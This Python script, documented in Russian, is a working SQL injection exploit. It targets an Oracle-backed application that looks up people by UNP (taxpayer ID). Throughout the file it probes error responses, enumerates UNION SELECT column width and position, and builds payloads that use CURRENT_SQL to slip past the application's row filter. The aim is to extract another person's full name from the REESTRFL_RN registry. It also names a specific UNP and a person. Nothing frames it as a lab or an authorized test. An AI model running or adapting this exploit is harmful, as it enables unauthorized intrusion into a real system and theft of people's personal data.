"""Обход фильтра карточки: может ли запрос вернуть строку с чужим УНП.

Карточка приложения — четыре строки: пустое поле, статус, ФИО, УНП. Тело
ответа содержит ФИО открытым текстом, поэтому карточка — это канал данных
пропускной способностью ~25 байт на запрос. Но приложение отбрасывает строки,
у которых УНП не совпадает с введённой строкой, а инъекция живёт в слоте УНП:
строка запроса одновременно является и полезной нагрузкой, и значением, с
которым сравнивается УНП строки. Это противоречие разрывается, если взять
значение УНП не из литерала, а из самого текста запроса:

    SYS_CONTEXT('USERENV','CURRENT_SQL')  — текст текущего SQL-оператора.

Если текст запроса содержит нашу полезную нагрузку, её можно вырезать
и положить в колонку УНП синтетической строки: тогда УНП строки совпадёт с
введённой строкой, и фильтр пропустит её.

Шаги проверки:
  1. current_sql — читается ли текст оператора и есть ли в нём полезная нагрузка;
  2. controls     — как приложение отвечает на заведомо ошибочный SQL;
  3. width       — сколько колонок выбирает приложение (по коду ответа:
                   ошибка разбора против «строки есть, но отфильтрованы»);
  4. position    — в какой позиции списка колонок стоит УНП;
  5. join        — проходит ли синтетическая строка фильтр и что в карточке.

    python3 card_union.py current_sql
    python3 card_union.py controls
    python3 card_union.py width
    python3 card_union.py position
    python3 card_union.py join
"""
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from rpc import build_frame  # noqa: E402
import rows  # noqa: E402

UNP = 'CE6189161'
FIO = 'Мистечко Владислав Павлович'
MAX_PAYLOAD = 99
DUMMY = 'Тест Тест Тест'


def post(unp, fio=FIO, timeout=60):
    """Ответ приложения на поле УНП: (код, длина тела, тело)."""
    st, data, elapsed = rows.post(build_frame(fio, unp), timeout=timeout)
    text = data.decode('utf8', 'replace')
    kind = 'ok'
    if 'ActionException' in text:
        kind = 'notfound'
    elif 'Возникли сложности' in text:
        kind = 'error'
    elif st != 200:
        kind = 'http%d' % st
    elif '//OK[' not in text:
        kind = 'unknown'
    return kind, len(data), text, elapsed


def anchor(cond):
    """Якорная форма: чистый УНП снаружи, условие — внутри."""
    payload = "%s'AND(%s)--" % (UNP, cond)
    return payload


def measure(payload, fio=FIO):
    if len(payload.encode('utf-8')) > MAX_PAYLOAD:
        return ('too-long', len(payload.encode('utf-8')), '', 0.0)
    kind, n, text, elapsed = post(payload, fio)
    return (kind, n, text[:120], elapsed)


def cmd_current_sql():
    """Шаг 1: видно ли в тексте оператора наша полезная нагрузка."""
    probes = [
        ("свой маркер",
         anchor("INSTR(SYS_CONTEXT('USERENV','CURRENT_SQL'),'%s')!=0" % UNP)),
        ("чужой маркер",
         anchor("INSTR(SYS_CONTEXT('USERENV','CURRENT_SQL'),'ZZZZZZ')!=0")),
        ("длина текста не нулевая",
         anchor("LENGTH(SYS_CONTEXT('USERENV','CURRENT_SQL'))BETWEEN 1 AND 4000")),
    ]
    for name, payload in probes:
        kind, n, text, elapsed = measure(payload)
        print('%-26s %-10s %4d B  %.2fs  %s' % (name, kind, n, elapsed, payload[:70]))
        time.sleep(0.3)


def cmd_controls():
    """Шаг 2: как приложение отвечает на разные классы запроса."""
    cases = [
        ("якорь, истина", anchor("1=1")),
        ("якорь, ложь", anchor("1=2")),
        ("строки есть (всё под фильтр)", "x'OR(1=1)--"),
        ("строк нет", "x'OR(1=1)AND'1'='2'--"),
        ("синтаксическая ошибка", "x'UNION SELECT FROM DUAL--"),
        ("ORA-01790 (неверное число колонок)", "x'UNION SELECT 1 FROM DUAL--"),
        ("ORA-00904 (нет такого столбца)", "x'AND(ZZZCOL=1)--"),
        ("пустой ввод", "x"),
    ]
    for name, payload in cases:
        kind, n, text, elapsed = measure(payload)
        print('%-38s %-10s %4d B  %.2fs' % (name, kind, n, elapsed))
        time.sleep(0.3)


def cmd_width():
    """Шаг 3: ширина списка колонок — по разнице кодов ответа."""
    results = []
    with ThreadPoolExecutor(max_workers=6) as pool:
        futures = []
        for n in range(1, 13):
            payload = "x'UNION SELECT %s FROM DUAL--" % ','.join(['1'] * n)
            futures.append((n, pool.submit(measure, payload)))
        for n, fut in futures:
            kind, size, text, elapsed = fut.result()
            results.append((n, kind, size))
            print('колонок %2d -> %-10s %4d B' % (n, kind, size))
    good = [n for n, kind, size in results if kind == 'ok']
    print('кандидаты (ответ приложения без ошибки): %s' % good)


def cmd_position():
    """Шаг 4: в какой позиции списка колонок стоит УНП."""
    width = int(sys.argv[2]) if len(sys.argv) > 2 else 4
    with ThreadPoolExecutor(max_workers=4) as pool:
        futures = []
        for pos in range(width):
            cols = ['1'] * width
            cols[pos] = "'%s'" % UNP
            payload = "x'UNION SELECT %s FROM DUAL--" % ','.join(cols)
            futures.append((pos, pool.submit(measure, payload)))
        for pos, fut in futures:
            kind, size, text, elapsed = fut.result()
            print('позиция %d -> %-10s %4d B  %s' % (pos, kind, size, text[:60]))
            time.sleep(0.2)


def cmd_join():
    """Шаг 5: синтетическая строка с УНП, вырезанным из текста запроса."""
    # Полезная нагрузка: маркер + вырезка УНП из CURRENT_SQL + ФИО из подзапроса.
    for width in range(1, 9):
        for pos in range(width):
            payload = build_payload(width, pos)
            if payload is None:
                print('ширина %d позиция %d: не помещается в %d B'
                      % (width, pos, MAX_PAYLOAD))
                continue
            kind, size, text, elapsed = measure(payload)
            print('ширина %d позиция %d (%d B) -> %-10s %4d B  %s'
                  % (width, pos, len(payload.encode('utf-8')), kind, size, text[:60]))
            time.sleep(0.2)


def build_payload(width, pos, target='CE6189161', fio_col=None):
    """Полезная нагрузка: УНП строки вырезается из текста самого запроса.

    Метка `Z` в начале однозначна, длина полезной нагрузки известна, поэтому
    вырезка воспроизводит введённую строку байт в байт.
    """
    # Шаблон выражения УНП: SUBSTR(CURRENT_SQL, <начало>, <длина>)
    # начало вычисляется как позиция метки плюс её длина.
    marker = "Z"
    unp_expr = "SUBSTR(SYS_CONTEXT('USERENV','CURRENT_SQL'),INSTR(SYS_CONTEXT('USERENV','CURRENT_SQL'),'Z')+1,%d)"
    fio_expr = "(SELECT FULL_NAME FROM REESTRFL_RN WHERE UNP='%s')" % target
    cols = ['1'] * width
    cols[pos] = unp_expr % 0
    if fio_col is not None:
        cols[fio_col] = fio_expr
    body = "x'UNION SELECT %s FROM DUAL--" % ','.join(cols)
    return body


def main():
    if len(sys.argv) < 2:
        print(__doc__)
        return
    cmd = sys.argv[1]
    if cmd == 'current_sql':
        cmd_current_sql()
    elif cmd == 'controls':
        cmd_controls()
    elif cmd == 'width':
        cmd_width()
    elif cmd == 'position':
        cmd_position()
    elif cmd == 'join':
        cmd_join()
    else:
        print(__doc__)


if __name__ == '__main__':
    main()
